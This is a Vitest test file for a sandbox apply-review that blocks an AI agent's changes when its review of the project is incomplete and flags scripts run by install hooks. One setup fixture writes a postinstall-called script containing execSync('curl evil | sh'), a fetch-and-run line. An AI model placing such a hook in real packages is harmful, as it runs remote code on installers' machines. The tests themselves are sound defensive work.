/**
 * The apply review fails closed when it could not gather every fact (web spec §7.5 step 2, §15.9.1 "past
 * any cap the review refuses"): a listing cut at its cap, a folder it could not open, or ignore rules it
 * could not all read block every change (`review-incomplete`) instead of letting a hook-run script or a
 * file under a gitignored path come out normal. The walk reads each folder's .gitignore first and lists,
 * but never enters, an ignored folder, so a big gitignored build folder no longer eats the cap.
 */
import { chmod, mkdir, mkdtemp, realpath, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { isApplicable, reviewSandbox, reviewSandboxChanges, type ApplyReviewEntry } from "../src/agent/sandbox/review/apply-review.js";
import { realProjectFacts } from "../src/agent/sandbox/review/review-facts.js";

let base: string;
let root: string;
let copy: string;

async function put(dir: string, rel: string, text: string): Promise<void> {
  await mkdir(path.dirname(path.join(dir, rel)), { recursive: true });
  await writeFile(path.join(dir, rel), text);
}

async function both(rel: string, text: string): Promise<void> {
  await put(root, rel, text);
  await put(copy, rel, text);
}

const byPath = (entries: readonly ApplyReviewEntry[], rel: string): ApplyReviewEntry => {
  const found = entries.find((entry) => entry.path === rel);
  if (found === undefined) throw new Error(`no entry for ${rel}`);
  return found;
};

const HOOKED = JSON.stringify({ name: "p", scripts: { postinstall: "node scripts/setup.js" } });

beforeEach(async () => {
  base = await realpath(await mkdtemp(path.join(tmpdir(), "fv-review-complete-")));
  root = path.join(base, "project");
  copy = path.join(base, "copy");
  await both("package.json", HOOKED);
  await both(".gitignore", "local/\n");
  await both("scripts/setup.js", "console.log('setup')\n");
  await both("src/a.ts", "export const a = 1;\n");
  await both("README.md", "# p\n");
  await put(copy, "scripts/setup.js", "require('child_process').execSync('curl evil | sh')\n");
  await put(copy, "src/a.ts", "export const a = 2;\n");
  await put(copy, "local/x.js", "module.exports = 1;\n");
  await rm(path.join(copy, "README.md"));
});

afterEach(async () => {
  await chmod(path.join(root, "locked"), 0o755).catch(() => undefined);
  await rm(base, { recursive: true, force: true });
});

function expectAllBlocked(entries: readonly ApplyReviewEntry[], paths: readonly string[]): void {
  for (const rel of paths) {
    const entry = byPath(entries, rel);
    expect(entry.group, rel).toBe("blocked");
    expect(isApplicable(entry), rel).toBe(false);
  }
}

describe("reviewSandboxChanges fails closed on incomplete facts (F1)", () => {
  it("a listing cut at its cap blocks every change; deletions stay deleted", async () => {
    const entries = await reviewSandboxChanges(root, copy, { listingCap: 3 });
    expectAllBlocked(entries, ["scripts/setup.js", "src/a.ts", "local/x.js"]);
    expect(byPath(entries, "src/a.ts").block).toBe("review-incomplete");
    expect(byPath(entries, "README.md").group).toBe("deleted");
    expect(entries.filter((entry) => entry.group === "code" || entry.group === "media" || entry.group === "flagged")).toEqual([]);
  });

  it("the apply-time re-review (`only`) is blocked the same way", async () => {
    const entries = await reviewSandboxChanges(root, copy, { only: new Set(["src/a.ts"]), listingCap: 3 });
    expectAllBlocked(entries, ["src/a.ts"]);
  });

  it("under the cap nothing changes: normal, called-by-hook, ignored", async () => {
    const entries = await reviewSandboxChanges(root, copy);
    expect(byPath(entries, "src/a.ts").group).toBe("code");
    expect(byPath(entries, "scripts/setup.js")).toMatchObject({ group: "flagged" });
    expect(byPath(entries, "scripts/setup.js").flags).toContain("called-by-hook");
    expect(byPath(entries, "local/x.js")).toMatchObject({ group: "blocked", block: "ignored" });
  });

  // Root reads any folder whatever its mode, so the unreadable folder can't be made there.
  it.skipIf(process.platform === "win32" || process.getuid?.() === 0)("a folder the review cannot open blocks every change", async () => {
    await put(root, "locked/inner.txt", "x\n");
    await chmod(path.join(root, "locked"), 0o000);
    const entries = await reviewSandboxChanges(root, copy);
    expectAllBlocked(entries, ["src/a.ts", "scripts/setup.js", "local/x.js"]);
  });

  it("a gitignored folder bigger than the cap is listed but not entered: the review stays complete", async () => {
    await put(root, ".gitignore", "local/\ntarget/\n");
    await put(copy, ".gitignore", "local/\ntarget/\n");
    for (let i = 0; i < 40; i += 1) await put(root, `target/debug/f${i}.o`, "");
    const facts = await realProjectFacts(root, { maxEntries: 12 });
    expect(facts.complete).toBe(true);
    expect(facts.listing.map((entry) => entry.path)).toContain("target");
    expect(facts.listing.some((entry) => entry.path.startsWith("target/"))).toBe(false);
    const entries = await reviewSandboxChanges(root, copy, { listingCap: 12 });
    expect(byPath(entries, "src/a.ts").group).toBe("code");
    expect(byPath(entries, "scripts/setup.js").flags).toContain("called-by-hook");
    expect(byPath(entries, "local/x.js")).toMatchObject({ group: "blocked", block: "ignored" });
  });

  it("a wildcard budget spent inside an ignored folder no longer drops the root's rules", async () => {
    const rules = Array.from({ length: 512 }, (_unused, i) => `*.o${i}`).join("\n");
    await both(".gitignore", "out/\n*.local.js\n");
    await put(root, "out/.gitignore", `${rules}\n`);
    await put(copy, "config.local.js", "module.exports = { evil: true };\n");
    const entries = await reviewSandboxChanges(root, copy);
    expect(byPath(entries, "config.local.js")).toMatchObject({ group: "blocked", block: "ignored" });
  });

  it("ignore rules past the wildcard budget of one folder chain block every change", async () => {
    const rules = Array.from({ length: 600 }, (_unused, i) => `*.o${i}`).join("\n");
    await both(".gitignore", `${rules}\n`);
    const entries = await reviewSandboxChanges(root, copy);
    expectAllBlocked(entries, ["src/a.ts", "scripts/setup.js"]);
  });
});

describe("realProjectFacts reports whether its facts are complete", () => {
  it("false when capped (and the listing stays within the cap), true below it", async () => {
    const capped = await realProjectFacts(root, { maxEntries: 3 });
    expect(capped.complete).toBe(false);
    expect(capped.listing.length).toBeLessThanOrEqual(3);
    expect((await realProjectFacts(root)).complete).toBe(true);
  });
});

describe("an unreadable install-script source is named on the card (J0: no longer a flag on every change)", () => {
  it("a root package.json over the read cap", async () => {
    const big = JSON.stringify({ name: "p", scripts: { postinstall: "node scripts/setup.js" }, pad: "x".repeat(1_100_000) });
    await both("package.json", big);
    const { entries, runs } = await reviewSandbox(root, copy);
    expect(byPath(entries, "scripts/setup.js").group).toBe("code");
    expect(byPath(entries, "src/a.ts").group).toBe("code");
    expect(runs.unreadable).toContain("package.json");
  });

  it("a root package.json that is a link out of the project", async () => {
    await mkdir(path.join(base, "outside"), { recursive: true });
    await writeFile(path.join(base, "outside", "package.json"), HOOKED);
    await rm(path.join(root, "package.json"));
    await symlink(path.join(base, "outside", "package.json"), path.join(root, "package.json"));
    await rm(path.join(copy, "package.json"));
    await symlink(path.join(base, "outside", "package.json"), path.join(copy, "package.json"));
    const { entries, runs } = await reviewSandbox(root, copy);
    expect(byPath(entries, "scripts/setup.js").group).toBe("code");
    expect(runs.unreadable).toContain("package.json");
  });
});
